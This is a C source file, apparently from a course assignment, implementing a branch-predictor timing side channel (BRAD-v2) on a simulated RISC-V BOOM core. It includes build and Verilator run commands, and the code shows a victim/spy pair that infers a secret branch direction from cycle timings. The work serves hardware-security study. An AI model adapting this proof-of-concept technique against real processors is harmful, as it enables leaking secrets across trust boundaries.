// BRAD-v2 (BRAnch Direction) side-channel attack -- BIM table, TAGE-backed.
//
// Same BIM-table side channel and same code shape as brad_v1.c (see that
// file's header for the full mechanism writeup) -- the only load-bearing
// difference is TRAIN_ROUNDS_V2 below and the config this is run against.
// Per Chavda's Table 9.1 (thesis p.56) and PROJECT_NOTES.md S2: BRAD-v1
// fails once TAGE is enabled (TAGE's longer history overrides BIM's
// direction), but BRAD-v2 is the SAME root-cause channel surviving under
// TAGE anyway, at the cost of needing more training rounds to show a
// reliable gap -- TAGE's longer global history makes the BIM's state
// collide/get-overridden more easily, so a short training burst that
// saturates the counter under NLP isn't enough to keep it stable once TAGE
// is in the loop. This file + brad_v1.c together are the assignment's
// built-in "vary a configuration, same mechanism" comparison.
//
// Mechanism follows the description in Chavda, "Side-Channel Attacks in
// RISC-V BOOM Front-End," VT thesis, 2023, Ch.5/Ch.6 -- original
// implementation, not copied from the thesis's prototype figure.
//
// Threat model: same-privilege-level covert channel (victim and spy are two
// call sites in one U-mode binary) -- see PROJECT_NOTES.md S4.4 on the open
// question of attempting a true cross-privilege split instead.
//
// Config: run against plain SmallBoomV3Config (default chain, includes
// TAGE) AND against SmallBoomV3TAGENoLoopConfig (default minus the loop
// predictor -- TAGE still present) -- both are expected to SUCCEED, the
// point of the comparison is training-round sensitivity, not a pass/fail
// split like BRAD-v1 vs. plain config.
//
// Build:
//   riscv64-unknown-elf-gcc -O0 -std=gnu99 -fno-common -fno-builtin-printf \
//     -march=rv64imafd -mabi=lp64d -mcmodel=medany \
//     -specs=htif_nano.specs \
//     -static -T ~/chipyard/tests/htif.ld -Wl,--wrap=atexit \
//     brad_v2.c ~/chipyard/tests/atexit-workaround.c -o brad_v2.riscv
//
// Run:
//   cd ~/chipyard/sims/verilator
//   make CONFIG=SmallBoomV3Config           run-binary BINARY=/path/to/brad_v2.riscv   # expect: SUCCEEDS
//   make CONFIG=SmallBoomV3TAGENoLoopConfig run-binary BINARY=/path/to/brad_v2.riscv   # expect: SUCCEEDS
//
// NOTE (per PROJECT_NOTES.md S4.3): Chavda reports BRAD-v2 is NOT reliable
// on Verilator (timing inaccuracy in the simulator) -- treat a Verilator-only
// run as a correctness sanity check, not a trustworthy final result. FPGA is
// the path Chavda used for a trustworthy number; caveat this in the report
// if FPGA access isn't available.
//
// TODO (flagged, not yet empirically verified -- see PROJECT_NOTES.md S6
// "How We Used AI" and S7): TRAIN_ROUNDS_V2 below is an UNVERIFIED GUESS.
// If the first real run shows a weak or absent timing gap, increase it
// (try 8 -> 16 -> 32...) before concluding the channel doesn't work under
// TAGE -- a too-short training burst looks identical to "channel doesn't
// exist" until ruled out empirically.

#include <stdint.h>
#include <stdio.h>

#define ATTACK_ROUNDS      1000   // total rounds; split evenly between the two guesses
#define TRAIN_ROUNDS_V2    32      // UNVERIFIED GUESS -- TAGE's longer global history
                                  // makes the BIM state harder to hold stable than
                                  // under NLP (brad_v1.c's TRAIN_ROUNDS=2); tune
                                  // empirically once this is actually run (see TODO above).

// The secret: which direction the victim's branch takes. In a real attack
// this is attacker-unknown; fixed here so we can check the spy's inferred
// guess against ground truth.
static volatile uint8_t secret_dir = 0;

static volatile uint32_t sink;

static inline uint64_t rdcycle(void) {
    uint64_t c;
    asm volatile ("rdcycle %0" : "=r"(c));
    return c;
}

// THE SHARED CONDITIONAL BRANCH SITE.
// Both victim and spy call this function with a direction bit; the single
// static conditional branch inside is the one BIM entry both parties
// contend over. Both sides of the branch do the same amount of visible
// work (one add, different constant) so the measured timing difference
// comes from misprediction-recovery cost, not from one side of the branch
// doing more architectural work than the other.
// Mark noinline so the compiler can't give victim and spy separate copies
// of the branch (which would defeat the whole collision).
__attribute__((noinline))
static void shared_branch(int taken) {
    if (taken) {
        sink += 1;
    } else {
        sink += 2;
    }
}

// Victim: repeatedly takes the branch in the secret's direction.
// TRAIN_ROUNDS_V2 consecutive calls, more than brad_v1.c needs, to hold the
// BIM's 2-bit saturating counter stable against TAGE's interference before
// the probe.
static inline void victim_train(void) {
    for (int i = 0; i < TRAIN_ROUNDS_V2; i++) {
        shared_branch(secret_dir);
    }
}

// Spy: takes the branch in a known guessed direction, timed. If the guess
// matches the direction the BIM counter is currently saturated toward, the
// branch predicts correctly (fast); if not, the core mispredicts and pays a
// pipeline-flush penalty (slow). Measuring which guess is consistently fast
// reveals secret_dir.
static inline uint64_t spy_probe(int guess) {
    uint64_t t0 = rdcycle();
    shared_branch(guess);
    uint64_t t1 = rdcycle();
    return t1 - t0;
}

int main(void) {
    uint64_t match_total = 0, mismatch_total = 0;
    int match_count = 0, mismatch_count = 0;

    for (int round = 0; round < ATTACK_ROUNDS; round++) {

        // --- Stage 1: victim saturates the shared BIM counter toward
        // secret_dir (TRAIN_ROUNDS_V2 consecutive calls).
        victim_train();

        // --- Stage 2: spy probes with ONE guess this round (alternating
        // guesses across rounds, not within a round, so the second probe
        // doesn't immediately overwrite the state the first probe just
        // read -- same discipline as brad_v1.c / PINK).
        int guess = round % 2;
        uint64_t t = spy_probe(guess);

        // We know secret_dir here only to LABEL the result for validation;
        // a real attacker wouldn't know it and would instead compare the
        // aggregate timing across many guess=0 trials vs many guess=1
        // trials to see which guess is systematically faster.
        if (guess == secret_dir) {
            match_total += t; match_count++;
        } else {
            mismatch_total += t; mismatch_count++;
        }
    }

    printf("secret_dir = %d\n", secret_dir);
    printf("guess MATCHED secret:    n=%d avg=%lu cycles  (expect: fast / predicted)\n",
           match_count, match_count ? (unsigned long)(match_total / match_count) : 0);
    printf("guess MISMATCHED secret: n=%d avg=%lu cycles  (expect: slow / mispredicted)\n",
           mismatch_count, mismatch_count ? (unsigned long)(mismatch_total / mismatch_count) : 0);
    printf("sink (ignore, prevents dead-code elim): %u\n", sink);

    return 0;
}
